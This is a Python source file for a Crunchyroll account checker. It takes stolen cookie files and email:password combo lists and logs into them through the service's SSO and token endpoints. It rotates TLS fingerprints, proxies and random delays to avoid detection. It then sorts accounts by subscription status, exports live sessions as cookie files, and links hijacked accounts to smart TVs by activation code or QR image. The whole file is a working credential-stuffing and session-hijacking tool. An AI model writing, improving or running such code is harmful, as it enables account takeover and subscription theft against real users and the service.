#!/usr/bin/env python3
"""
checker.py — 100% True Crunchyroll Core Engine (Merged v4 + 3P + TLS Rotation + QR + TV Linker)
"""

import os
import re
import io
import json
import uuid
import math
import time
import random
import base64
import hashlib
import zipfile
import logging
from pathlib import Path
from datetime import datetime, timezone
from typing import Tuple, Optional, Dict, List
from urllib.parse import urlparse, parse_qs

from curl_cffi import requests as cffi_requests

log = logging.getLogger("CrunchyChecker")

PROXY_URL = os.environ.get("PROXY_URL", "").strip()

# Crunchyroll Endpoints
SSO_URL = "https://sso.crunchyroll.com/api/login"
TOKEN_URL = "https://beta-api.crunchyroll.com/auth/v1/token"
ME_URL = "https://beta-api.crunchyroll.com/accounts/v1/me"
SUBS_V4_URL = "https://beta-api.crunchyroll.com/subs/v4/accounts/{account_id}/subscriptions"
SUBS_3P_URL = "https://beta-api.crunchyroll.com/subs/v1/subscriptions/{external_id}/third_party_products"
TV_ENDPOINTS = [
    "https://beta-api.crunchyroll.com/auth/v1/device",
    "https://www.crunchyroll.com/auth/v1/device",
]

BASIC_AUTH_COOKIE = "Basic bm9haWhkZXZtXzZpeWcwYThsMHE6"
BASIC_AUTH_SSO = "Basic a21qN2ltaGp0X3E5MGxjYnp6c2o6"

IMPERSONATE_PROFILES = ["chrome124", "chrome120", "chrome116", "edge101", "safari17_0"]

COUNTRY_FLAGS: Dict[str, Tuple[str, str]] = {
    "AF": ("Afghanistan", "🇦🇫"), "AL": ("Albania", "🇦🇱"), "DZ": ("Algeria", "🇩🇿"),
    "AR": ("Argentina", "🇦🇷"), "AM": ("Armenia", "🇦🇲"), "AU": ("Australia", "🇦🇺"),
    "AT": ("Austria", "🇦🇹"), "AZ": ("Azerbaijan", "🇦🇿"), "BH": ("Bahrain", "🇧🇭"),
    "BD": ("Bangladesh", "🇧🇩"), "BY": ("Belarus", "🇧🇾"), "BE": ("Belgium", "🇧🇪"),
    "BO": ("Bolivia", "🇧🇴"), "BA": ("Bosnia", "🇧🇦"), "BR": ("Brazil", "🇧🇷"),
    "BG": ("Bulgaria", "🇧🇬"), "KH": ("Cambodia", "🇰🇭"), "CA": ("Canada", "🇨🇦"),
    "CL": ("Chile", "🇨🇱"), "CN": ("China", "🇨🇳"), "CO": ("Colombia", "🇨🇴"),
    "CR": ("Costa Rica", "🇨🇷"), "HR": ("Croatia", "🇭🇷"), "CY": ("Cyprus", "🇨🇾"),
    "CZ": ("Czech Republic", "🇨🇿"), "DK": ("Denmark", "🇩🇰"), "DO": ("Dominican Republic", "🇩🇴"),
    "EC": ("Ecuador", "🇪🇨"), "EG": ("Egypt", "🇪🇬"), "SV": ("El Salvador", "🇸🇻"),
    "EE": ("Estonia", "🇪🇪"), "FI": ("Finland", "🇫🇮"), "FR": ("France", "🇫🇷"),
    "GE": ("Georgia", "🇬🇪"), "DE": ("Germany", "🇩🇪"), "GH": ("Ghana", "🇬🇭"),
    "GR": ("Greece", "🇬🇷"), "GT": ("Guatemala", "🇬🇹"), "HN": ("Honduras", "🇭🇳"),
    "HK": ("Hong Kong", "🇭🇰"), "HU": ("Hungary", "🇭🇺"), "IS": ("Iceland", "🇮🇸"),
    "IN": ("India", "🇮🇳"), "ID": ("Indonesia", "🇮🇩"), "IQ": ("Iraq", "🇮🇶"),
    "IE": ("Ireland", "🇮🇪"), "IL": ("Israel", "🇮🇱"), "IT": ("Italy", "🇮🇹"),
    "JM": ("Jamaica", "🇯🇲"), "JP": ("Japan", "🇯🇵"), "JO": ("Jordan", "🇯🇴"),
    "KZ": ("Kazakhstan", "🇰🇿"), "KE": ("Kenya", "🇰🇪"), "KR": ("South Korea", "🇰🇷"),
    "KW": ("Kuwait", "🇰🇼"), "LV": ("Latvia", "🇱🇻"), "LB": ("Lebanon", "🇱🇧"),
    "LT": ("Lithuania", "🇱🇹"), "LU": ("Luxembourg", "🇱🇺"), "MY": ("Malaysia", "🇲🇾"),
    "MV": ("Maldives", "🇲🇻"), "MT": ("Malta", "🇲🇹"), "MX": ("Mexico", "🇲🇽"),
    "MD": ("Moldova", "🇲🇩"), "MN": ("Mongolia", "🇲🇳"), "MA": ("Morocco", "🇲🇦"),
    "MM": ("Myanmar", "🇲🇲"), "NP": ("Nepal", "🇳🇵"), "NL": ("Netherlands", "🇳🇱"),
    "NZ": ("New Zealand", "🇳🇿"), "NI": ("Nicaragua", "🇳🇮"), "NG": ("Nigeria", "🇳🇬"),
    "NO": ("Norway", "🇳🇴"), "OM": ("Oman", "🇴🇲"), "PK": ("Pakistan", "🇵🇰"),
    "PA": ("Panama", "🇵🇦"), "PY": ("Paraguay", "🇵🇾"), "PE": ("Peru", "🇵🇪"),
    "PH": ("Philippines", "🇵🇭"), "PL": ("Poland", "🇵🇱"), "PT": ("Portugal", "🇵🇹"),
    "PR": ("Puerto Rico", "🇵🇷"), "QA": ("Qatar", "🇶🇦"), "RO": ("Romania", "🇷🇴"),
    "RU": ("Russia", "🇷🇺"), "SA": ("Saudi Arabia", "🇸🇦"), "RS": ("Serbia", "🇷🇸"),
    "SG": ("Singapore", "🇸🇬"), "SK": ("Slovakia", "🇸🇰"), "SI": ("Slovenia", "🇸🇮"),
    "ZA": ("South Africa", "🇿🇦"), "ES": ("Spain", "🇪🇸"), "LK": ("Sri Lanka", "🇱🇰"),
    "SE": ("Sweden", "🇸🇪"), "CH": ("Switzerland", "🇨🇭"), "TW": ("Taiwan", "🇹🇼"),
    "TH": ("Thailand", "🇹🇭"), "TT": ("Trinidad & Tobago", "🇹🇹"), "TN": ("Tunisia", "🇹🇳"),
    "TR": ("Turkey", "🇹🇷"), "UA": ("Ukraine", "🇺🇦"), "AE": ("UAE", "🇦🇪"),
    "GB": ("United Kingdom", "🇬🇧"), "US": ("United States", "🇺🇸"), "UY": ("Uruguay", "🇺🇾"),
    "UZ": ("Uzbekistan", "🇺🇿"), "VE": ("Venezuela", "🇻🇪"), "VN": ("Vietnam", "🇻🇳"),
}

PLAN_NORMALIZE = {
    "cr_premium": "Fan",
    "cr_fanpack": "Mega Fan",
    "cr_super_fanpack": "Ultimate Fan",
    "cr_superfanpack": "Ultimate Fan",
    "cr_premium_plus": "Ultimate Fan",
}


def _new_stealth_session() -> cffi_requests.Session:
    profile = random.choice(IMPERSONATE_PROFILES)
    proxies = {"http": PROXY_URL, "https": PROXY_URL} if PROXY_URL else None
    return cffi_requests.Session(impersonate=profile, proxies=proxies)


def format_country(cc: str) -> str:
    cc = (cc or "").strip().upper()
    if cc in COUNTRY_FLAGS:
        name, flag = COUNTRY_FLAGS[cc]
        return f"{flag} {name}"
    return f"🌍 {cc or 'Global'}"


def calc_remaining_days(expiry_str: str) -> int:
    try:
        clean = expiry_str.split("T")[0]
        exp = datetime.strptime(clean, "%Y-%m-%d").replace(tzinfo=timezone.utc)
        now = datetime.now(timezone.utc)
        return math.floor((exp - now).total_seconds() / 86400)
    except Exception:
        return 0


# ==============================================================================
# 1. GOOGLE-LENS STYLE MULTI-PASS QR IMAGE DECODER
# ==============================================================================
def extract_tv_code_from_text(raw_input: str) -> str:
    raw_input = (raw_input or "").strip()
    if "code=" in raw_input.lower():
        parsed = urlparse(raw_input)
        qs = parse_qs(parsed.query)
        code_list = qs.get("code") or qs.get("CODE")
        if code_list:
            return re.sub(r"[^A-Z0-9]", "", code_list[0].upper())
    return re.sub(r"[^A-Z0-9]", "", raw_input.upper())


def decode_qr_google_lens_style(img_bytes: bytes) -> Optional[str]:
    decoded_url = None

    try:
        import cv2
        import numpy as np

        arr = np.frombuffer(img_bytes, np.uint8)
        img = cv2.imdecode(arr, cv2.IMREAD_COLOR)
        if img is not None:
            h, w = img.shape[:2]
            gray = cv2.cvtColor(img, cv2.COLOR_BGR2GRAY)
            if max(h, w) < 1000:
                scale = 1200 / max(h, w)
                gray = cv2.resize(gray, None, fx=scale, fy=scale, interpolation=cv2.INTER_CUBIC)

            ch, cw = gray.shape[:2]
            crop = gray[int(ch * 0.1):int(ch * 0.9), int(cw * 0.1):int(cw * 0.9)]
            _, otsu = cv2.threshold(gray, 0, 255, cv2.THRESH_BINARY + cv2.THRESH_OTSU)
            adap = cv2.adaptiveThreshold(gray, 255, cv2.ADAPTIVE_THRESH_GAUSSIAN_C, cv2.THRESH_BINARY, 51, 10)

            candidates = [img, gray, crop, otsu, adap]
            detector = cv2.QRCodeDetector()

            for cand in candidates:
                data, _, _ = detector.detectAndDecode(cand)
                if data and data.strip():
                    decoded_url = data.strip()
                    break

            if not decoded_url:
                try:
                    from pyzbar.pyzbar import decode as zbar_decode
                    for cand in candidates:
                        res = zbar_decode(cand)
                        if res:
                            decoded_url = res[0].data.decode("utf-8", errors="ignore").strip()
                            if decoded_url:
                                break
                except Exception:
                    pass
    except Exception as e:
        log.debug(f"[QR-CV2] Local decode note: {e}")

    if not decoded_url:
        try:
            r = cffi_requests.post(
                "https://api.qrserver.com/v1/read-qr-code/",
                files={"file": ("qr.jpg", img_bytes, "image/jpeg")},
                timeout=12,
            )
            if r.status_code == 200:
                j = r.json()
                txt = j[0]["symbol"][0].get("data")
                if txt:
                    decoded_url = txt.strip()
        except Exception as e:
            log.debug(f"[QR-API] Fallback error: {e}")

    return decoded_url


# ==============================================================================
# 2. MERGED STRICT COOKIE & COMBO PARSER (NO RANDOM UUID FALSE POSITIVES)
# ==============================================================================
def strip_account_headers(text: str) -> str:
    """Strips previous checker summary headers while preserving cookie lines."""
    clean_lines = []
    skip_prefixes = (
        "# account", "# email", "# active", "# plan", "# expires",
        "# expiry", "# country", "# user", "# status", "# exported", "====",
    )
    for line in text.splitlines():
        s = line.strip()
        if not s:
            continue
        if s.lower().startswith(skip_prefixes):
            continue
        clean_lines.append(line)
    return "\n".join(clean_lines)


def parse_cookies_smart(content: str, filename: str = "") -> Dict[str, str]:
    cookies: Dict[str, str] = {}
    cleaned_content = strip_account_headers(content)

    # 1. JSON array/dict cookie export
    stripped = cleaned_content.strip()
    if stripped.startswith(("[", "{")):
        try:
            parsed_json = json.loads(stripped)
            if isinstance(parsed_json, list):
                for entry in parsed_json:
                    if isinstance(entry, dict) and entry.get("name") and entry.get("value"):
                        cookies[str(entry["name"]).strip()] = str(entry["value"]).strip()
            elif isinstance(parsed_json, dict):
                for k, v in parsed_json.items():
                    if isinstance(v, str):
                        cookies[k.strip()] = v.strip()
        except Exception:
            pass

    # 2. Netscape / Tab-separated / Key=Value lines
    for line in cleaned_content.splitlines():
        line = line.strip()
        if not line or line.startswith(("#", "//")):
            if line.startswith("#HttpOnly_"):
                line = line[10:]
            else:
                continue
        parts = line.split("\t")
        if len(parts) >= 7 and parts[5].strip():
            cookies[parts[5].strip()] = parts[6].strip()
        elif len(parts) >= 2 and parts[0].strip() and "@" not in parts[0]:
            cookies[parts[0].strip()] = parts[1].strip()
        elif "=" in line and not line.startswith(("{", "[")):
            for pair in line.split(";"):
                if "=" in pair:
                    k, _, v = pair.strip().partition("=")
                    if k.strip() and v.strip():
                        cookies[k.strip()] = v.strip()

    # Normalize etp-rt hyphen variant
    if "etp-rt" in cookies and "etp_rt" not in cookies:
        cookies["etp_rt"] = cookies["etp-rt"]

    # 3. Explicit regex for etp_rt / rt_id
    if "etp_rt" not in cookies:
        for pat in [
            r'etp_rt[=\s]+([a-f0-9-]{32,40})',
            r'etp_rt["\']?\s*:\s*["\']([^"\']{20,})',
            r'rt_id["\']?\s*:\s*["\']([^"\']{20,})',
        ]:
            m = re.search(pat, cleaned_content, re.IGNORECASE)
            if m:
                cookies["etp_rt"] = m.group(1).strip()
                break

    # 4. Decode etp_jwt payload for rt_id, device_id, anonymous_id, user_id
    jwt_match = re.search(r'etp_jwt[=\s":]+(eyJ[^\s;"\']+)', cleaned_content)
    if jwt_match:
        jwt_val = jwt_match.group(1).strip()
        try:
            payload = jwt_val.split(".")[1]
            payload += "=" * (4 - len(payload) % 4)
            data = json.loads(base64.b64decode(payload))
            if data.get("rt_id") and "etp_rt" not in cookies:
                cookies["etp_rt"] = data["rt_id"]
            if data.get("device_id") and "device_id" not in cookies:
                cookies["device_id"] = data["device_id"]
            if data.get("anonymous_id") and "ajs_anonymous_id" not in cookies:
                cookies["ajs_anonymous_id"] = data["anonymous_id"]
            if data.get("etp_user_id") and "ajs_user_id" not in cookies:
                cookies["ajs_user_id"] = data["etp_user_id"]
        except Exception:
            pass

    # 5. Filename UUID fallback
    uuid_pat = r'\b([a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12})\b'
    if "etp_rt" not in cookies and filename:
        m = re.search(uuid_pat, filename, re.IGNORECASE)
        if m:
            cookies["etp_rt"] = m.group(1)

    return cookies


def build_netscape_cookie_text(jar: Dict[str, str], email: str = "", plan: str = "", expiry: str = "") -> str:
    """Browser-compatible Netscape cookie builder."""
    exp = "1824367390"
    secure_names = {"etp_rt", "device_id", "cf_clearance", "c_locale", "cr_exp", "FPID", "FPAU", "__cf_bm"}
    lines = [
        "# Netscape HTTP Cookie File",
        f"# Account: {email} | Plan: {plan} | Expiry: {expiry}",
        "# Exported by @hawkins_verse",
    ]
    order = ["etp_rt", "device_id", "ajs_user_id", "ajs_anonymous_id", "c_locale", "cf_clearance"]
    seen = set()
    for name in order:
        if jar.get(name):
            sec = "TRUE" if name in secure_names else "FALSE"
            lines.append(f".crunchyroll.com\tTRUE\t/\t{sec}\t{exp}\t{name}\t{jar[name]}")
            seen.add(name)
    for name, val in jar.items():
        if name in seen or not val:
            continue
        sec = "TRUE" if name in secure_names else "FALSE"
        domain = ".sso.crunchyroll.com" if name.startswith("Optanon") or name == "_dd_s" else ".crunchyroll.com"
        if name in ("anonymous_antiphishing_warning", "bitmovin_analytics_uuid", "muxData"):
            lines.append(f"www.crunchyroll.com\tFALSE\t/\tFALSE\t{exp}\t{name}\t{val}")
        else:
            lines.append(f"{domain}\tTRUE\t/\t{sec}\t{exp}\t{name}\t{val}")
    return "\n".join(lines)


def extract_items_from_upload(filename: str, raw_bytes: bytes) -> List[Dict]:
    items: List[Dict] = []
    valid_exts = (".txt", ".lce", ".json")

    def _parse_blob(name: str, text: str):
        jar = parse_cookies_smart(text, name)
        if jar.get("etp_rt"):
            etp = jar["etp_rt"]
            uid = hashlib.md5(etp.encode()).hexdigest()[:14]
            items.append({
                "id": f"ck_{uid}",
                "kind": "cookie",
                "raw": text.strip(),
                "label": Path(name).name,
            })
            return

        for line in text.splitlines():
            clean = re.split(r'\s+\|\s+', line.strip())[0].strip()
            if not clean or clean.startswith("#") or "\t" in clean:
                continue
            if re.match(r'^[\w\.-]+@[\w\.-]+\.\w+:[^\s]+$', clean):
                em, _, pw = clean.partition(":")
                uid = hashlib.md5(em.lower().encode()).hexdigest()[:14]
                items.append({
                    "id": f"acc_{uid}",
                    "kind": "combo",
                    "raw": f"{em.strip()}:{pw.strip()}",
                    "label": em.strip(),
                })

    if filename.lower().endswith(".zip") or zipfile.is_zipfile(io.BytesIO(raw_bytes)):
        with zipfile.ZipFile(io.BytesIO(raw_bytes), "r") as zf:
            for member in zf.namelist():
                if member.lower().endswith(valid_exts) and not member.startswith("__MACOSX"):
                    txt = zf.read(member).decode("utf-8", errors="ignore")
                    _parse_blob(os.path.basename(member), txt)
    else:
        txt = raw_bytes.decode("utf-8", errors="ignore")
        _parse_blob(filename, txt)

    return items


# ==============================================================================
# 3. 100% TRUE DUAL SUBSCRIPTION VERIFICATION (V4 + THIRD-PARTY CHANNELS)
# ==============================================================================
def _fetch_sub_details(sess: cffi_requests.Session, access_token: str, account_id: str) -> Tuple[str, Optional[Dict], str]:
    headers = {
        "Authorization": f"Bearer {access_token}",
        "Accept": "application/json, text/plain, */*",
    }
    r_me = sess.get(ME_URL, headers=headers, timeout=12)
    if r_me.status_code == 429:
        return "RATE_LIMITED", None, "ME_429"
    if r_me.status_code != 200:
        return "DEAD", None, f"ME_HTTP_{r_me.status_code}"

    me = r_me.json()
    email = me.get("email") or "unknown"
    ext_id = me.get("external_id") or ""
    email_verified = bool(me.get("email_verified", False))

    if not ext_id:
        return "DEAD", None, "NO_EXTERNAL_ID"

    # PASS 1: Direct Crunchyroll v4 Subscription Endpoint
    r_sub = sess.get(SUBS_V4_URL.format(account_id=account_id), headers=headers, timeout=12)
    if r_sub.status_code == 429:
        return "RATE_LIMITED", None, "SUBS_V4_429"
    if r_sub.status_code == 200:
        subs = r_sub.json().get("subscriptions") or []
        if subs:
            cur = next((s for s in subs if s.get("current")), subs[0])
            plan = cur.get("plan") or {}
            status_str = str(cur.get("status") or "").lower()
            nxt = cur.get("nextRenewalDate") or ""
            expiry = nxt.split("T")[0] if nxt else "N/A"
            days = calc_remaining_days(expiry) if expiry != "N/A" else 1

            # Strict active check: not onHold, not expired, and status active/trial
            if cur.get("onHold") or plan.get("onHold") or status_str in ("expired", "cancelled", "inactive") or (expiry != "N/A" and days < 0):
                return "EXPIRED", None, f"EXPIRED_V4 ({expiry})"

            tier = plan.get("tier") or {}
            raw_plan = tier.get("text") or tier.get("value") or (plan.get("name") or {}).get("value") or "Premium"
            plan_name = PLAN_NORMALIZE.get(raw_plan.lower(), raw_plan.replace("cr_", "").replace("_", " ").title())

            streams = "4 Streams" if "ultimate" in plan_name.lower() else ("4 Streams" if "mega" in plan_name.lower() else "1 Stream")
            for b in plan.get("benefits") or []:
                if (b.get("name") or "").startswith("concurrent_streams."):
                    streams = b.get("text") or streams
                    break

            cc = cur.get("countryCode") or plan.get("countryCode") or "US"
            auto_renew = bool(cur.get("autoRenew", True))
            pay_source = cur.get("paymentMethodType") or cur.get("source") or "Direct Billing"

            return "VALID", {
                "email": email,
                "email_verified": email_verified,
                "plan": plan_name,
                "expiry": expiry,
                "days": max(0, days),
                "streams": streams,
                "auto_renew": auto_renew,
                "payment_source": pay_source,
                "country_code": cc,
                "country_display": format_country(cc),
                "access_token": access_token,
            }, "VALID_V4"

    # PASS 2: Third-Party Channel Billing (Amazon Prime / Apple / Roku)
    r_3p = sess.get(SUBS_3P_URL.format(external_id=ext_id), headers=headers, timeout=12)
    if r_3p.status_code == 429:
        return "RATE_LIMITED", None, "SUBS_3P_429"
    if r_3p.status_code == 200:
        data_3p = r_3p.json()
        items = data_3p.get("items") or []
        if items and data_3p.get("total", len(items)) > 0:
            item = items[0]
            prod = item.get("product") or {}
            raw_p = prod.get("name") or item.get("name") or "Mega Fan"
            plan_name = PLAN_NORMALIZE.get(raw_p.lower(), raw_p.replace("cr_", "").replace("_", " ").title())
            expiry = (item.get("expiration_date") or "")[:10] or "N/A"
            days = calc_remaining_days(expiry) if expiry != "N/A" else 1

            if expiry != "N/A" and days < 0:
                return "EXPIRED", None, f"EXPIRED_3P ({expiry})"

            auto_renew = bool(item.get("auto_renew", False))
            pay_source = item.get("source") or prod.get("source") or "3P Channel"

            return "VALID", {
                "email": email,
                "email_verified": email_verified,
                "plan": plan_name,
                "expiry": expiry,
                "days": max(0, days),
                "streams": "4 Streams (Channel)",
                "auto_renew": auto_renew,
                "payment_source": pay_source,
                "country_code": "US",
                "country_display": f"🌍 {pay_source}",
                "access_token": access_token,
            }, "VALID_3P"

    return "FREE", None, f"FREE ({email})"


def verify_vault_item(item: Dict) -> Tuple[str, Optional[Dict], str]:
    """
    On-demand verification with human jitter & rotated TLS fingerprint.
    Returns: ('VALID' | 'DEAD' | 'FREE' | 'EXPIRED' | 'RATE_LIMITED', info_dict, reason)
    """
    time.sleep(random.uniform(0.35, 0.85))

    kind = item.get("kind", "cookie")
    raw = item.get("raw", "")
    sess = _new_stealth_session()

    # 1. Cookie Flow (Slim auth cookies only -> avoids 403/header bloat)
    if kind == "cookie":
        jar = parse_cookies_smart(raw, item.get("label", ""))
        etp = jar.get("etp_rt")
        if not etp:
            return "DEAD", None, "NO_ETP_RT"

        dev_id = jar.get("device_id") or str(uuid.uuid4())
        anon_id = jar.get("ajs_anonymous_id") or dev_id
        tok_headers = {
            "Authorization": BASIC_AUTH_COOKIE,
            "Content-Type": "application/x-www-form-urlencoded",
            "Etp-Anonymous-Id": anon_id,
            "Origin": "https://www.crunchyroll.com",
            "Referer": "https://www.crunchyroll.com/discover",
        }
        tok_body = f"device_id={dev_id}&device_type=Chrome%20on%20Windows&grant_type=etp_rt_cookie"
        slim_cookies = {"etp_rt": etp}
        if "device_id" in jar:
            slim_cookies["device_id"] = jar["device_id"]

        try:
            r_tok = sess.post(TOKEN_URL, headers=tok_headers, data=tok_body.encode(), cookies=slim_cookies, timeout=12)
            if r_tok.status_code == 429:
                return "RATE_LIMITED", None, "TOKEN_429"
            if r_tok.status_code != 200:
                return "DEAD", None, f"TOKEN_HTTP_{r_tok.status_code}"

            tj = r_tok.json()
            access_token = tj.get("access_token")
            account_id = tj.get("account_id")
            if not access_token or not account_id:
                return "DEAD", None, "NO_ACCESS_TOKEN"

            st, info, rsn = _fetch_sub_details(sess, access_token, account_id)
            if st == "VALID" and info:
                merged_jar = {**jar, **sess.cookies.get_dict()}
                merged_jar["etp_rt"] = merged_jar.get("etp_rt") or etp
                merged_jar["device_id"] = merged_jar.get("device_id") or dev_id
                info["device_id"] = dev_id
                info["cookies"] = {"etp_rt": merged_jar["etp_rt"], "device_id": dev_id}
                info["kind"] = "Cookie"
                info["netscape_txt"] = build_netscape_cookie_text(merged_jar, info["email"], info["plan"], info["expiry"])
            return st, info, rsn
        except Exception as e:
            return "RATE_LIMITED", None, f"COOKIE_NET_ERR: {str(e)[:40]}"

    # 2. Email:Password Login Flow
    em, _, pw = raw.partition(":")
    dev_id = str(uuid.uuid4())
    sso_payload = json.dumps(
        {"email": em.strip(), "password": pw.strip(), "recaptchaToken": "", "eventSettings": {}},
        separators=(",", ":"),
    )
    aws_hash = hashlib.sha256(sso_payload.encode()).hexdigest()
    sso_headers = {
        "x-amz-content-sha256": aws_hash,
        "Content-Type": "application/json",
        "Accept": "*/*",
        "Origin": "https://sso.crunchyroll.com",
        "Referer": "https://sso.crunchyroll.com/login",
    }
    try:
        r1 = sess.post(SSO_URL, data=sso_payload.encode(), headers=sso_headers, timeout=15)
        if r1.status_code == 429 or '"too_many_requests"' in r1.text:
            return "RATE_LIMITED", None, "SSO_429_RATE_LIMIT"
        if '"invalid_credentials"' in r1.text or r1.status_code in (401, 403):
            return "DEAD", None, "INVALID_CREDENTIALS"

        tok_headers = {
            "Authorization": BASIC_AUTH_SSO,
            "Content-Type": "application/x-www-form-urlencoded",
            "Etp-Anonymous-Id": dev_id,
            "Origin": "https://www.crunchyroll.com",
            "Referer": "https://www.crunchyroll.com/",
        }
        tok_body = f"grant_type=etp_rt_cookie&device_id={dev_id}&device_type=Chrome%20on%20Windows"
        r2 = sess.post(TOKEN_URL, data=tok_body.encode(), headers=tok_headers, timeout=15)
        if r2.status_code == 429:
            return "RATE_LIMITED", None, "COMBO_TOKEN_429"
        if r2.status_code != 200:
            return "DEAD", None, f"COMBO_TOKEN_HTTP_{r2.status_code}"

        tj = r2.json()
        access_token = tj.get("access_token")
        account_id = tj.get("account_id")
        if not access_token or not account_id:
            return "DEAD", None, "COMBO_NO_TOKEN"

        st, info, rsn = _fetch_sub_details(sess, access_token, account_id)
        if st == "VALID" and info:
            jar = sess.cookies.get_dict()
            jar.setdefault("device_id", dev_id)
            info["device_id"] = dev_id
            info["cookies"] = jar
            info["kind"] = "Email:Pass"
            info["password"] = pw.strip()
            info["netscape_txt"] = build_netscape_cookie_text(jar, info["email"], info["plan"], info["expiry"])
        return st, info, rsn
    except Exception as e:
        return "RATE_LIMITED", None, f"COMBO_NET_ERR: {str(e)[:40]}"


# ==============================================================================
# 4. SMART TV ACTIVATOR (Links Code / QR URL to Verified Account)
# ==============================================================================
def activate_tv_device(acc_info: Dict, raw_code_or_url: str) -> Tuple[bool, Dict]:
    clean_code = extract_tv_code_from_text(raw_code_or_url)
    anon_id = acc_info.get("device_id") or str(uuid.uuid4())
    access_token = acc_info["access_token"]
    cookies = acc_info.get("cookies") or {}

    debug_info = {"code": clean_code, "anon_id": anon_id, "attempts": [], "error": None}
    if len(clean_code) < 5:
        debug_info["error"] = "Invalid TV code format"
        return False, debug_info

    sess = _new_stealth_session()
    headers = {
        "Accept": "application/json, text/plain, */*",
        "Authorization": f"Bearer {access_token}",
        "Content-Type": "application/json",
        "Origin": "https://www.crunchyroll.com",
        "Referer": f"https://www.crunchyroll.com/activate?code={clean_code}&device=Android%20TV",
        "ETP-Anonymous-Id": anon_id,
    }

    for url in TV_ENDPOINTS:
        try:
            resp = sess.post(url, headers=headers, cookies=cookies, json={"user_code": clean_code}, timeout=15)
            body_preview = resp.text[:300]
            log.info(f"[TV-ACTIVATE] {url} | Code={clean_code} | HTTP {resp.status_code} | Body={body_preview}")
            debug_info["attempts"].append({"url": url, "status": resp.status_code, "body": body_preview})

            if resp.status_code in (200, 204):
                try:
                    rj = resp.json()
                    if isinstance(rj, dict) and (rj.get("error") or rj.get("code") in ("invalid_grant", "invalid_code", "expired_token")):
                        debug_info["error"] = f"Rejected: {rj}"
                        continue
                except Exception:
                    pass
                return True, debug_info

            debug_info["error"] = f"HTTP {resp.status_code}: {body_preview}"
        except Exception as e:
            debug_info["error"] = str(e)

    return False, debug_info
